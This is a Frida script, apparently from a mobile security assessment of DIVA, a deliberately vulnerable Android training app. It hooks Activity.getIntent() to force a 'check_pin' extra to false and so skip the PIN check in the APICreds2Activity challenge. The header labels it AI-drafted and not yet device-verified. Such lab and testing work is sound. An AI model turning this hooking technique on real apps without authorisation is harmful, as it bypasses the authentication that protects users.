/**
 * diva-access-control-bypass.js
 *
 * Provenance: ORIGINAL. Written directly against DIVA's pinned source
 * (Phase 3 source review, apps/diva/findings.yml DV-10), not adapted from a
 * public script.
 *
 * Status: DRAFTED BY AI, NOT YET DEVICE-VERIFIED (and DIVA's APK has not
 * even been built yet — see Phase 3 limits — so this cannot be run until
 * the APK exists). -> becomes "verified on device on <date>"
 * only after Phase 8, and only once the APK is built and hash-pinned.
 *
 * Target: DIVA's jakhar.aseem.diva.APICreds2Activity (Access Control
 * Issues – Part 2).
 *
 * Static basis (DV-10): the activity reads an Intent extra "check_pin" and
 * skips the PIN check entirely when it is false (source review, not yet
 * confirmed against a built APK). This script demonstrates the dynamic
 * confirmation step named in that finding: launch the activity with that
 * extra forced, via Activity.getIntent() hooking instead of am start, so it
 * works whether or not the activity is exported.
 *
 * MASVS-PLATFORM-1, MASTG-TEST-0364 (Exported Activities Exposing Sensitive Functionality).
 *
 * Usage:
 *   frida -U -f jakhar.aseem.diva -l frida/diva-access-control-bypass.js --no-pause
 *   (then navigate to the "Access Control - 2" challenge in the app UI)
 */
'use strict';

function log(msg) { console.log('[diva-access-control] ' + msg); }

Java.perform(function () {
  try {
    var Activity = Java.use('android.app.Activity');
    Activity.getIntent.implementation = function () {
      var intent = this.getIntent();
      try {
        var className = this.getClass().getName();
        if (className.indexOf('APICreds2Activity') !== -1) {
          log('APICreds2Activity.getIntent() intercepted; forcing check_pin=false');
          intent.putExtra('check_pin', false);
        }
      } catch (e) {
        log('could not inspect/modify intent: ' + e);
      }
      return intent;
    };
    log('Activity.getIntent() hook installed');
  } catch (e) {
    log('ERROR: could not hook Activity.getIntent: ' + e);
  }
});
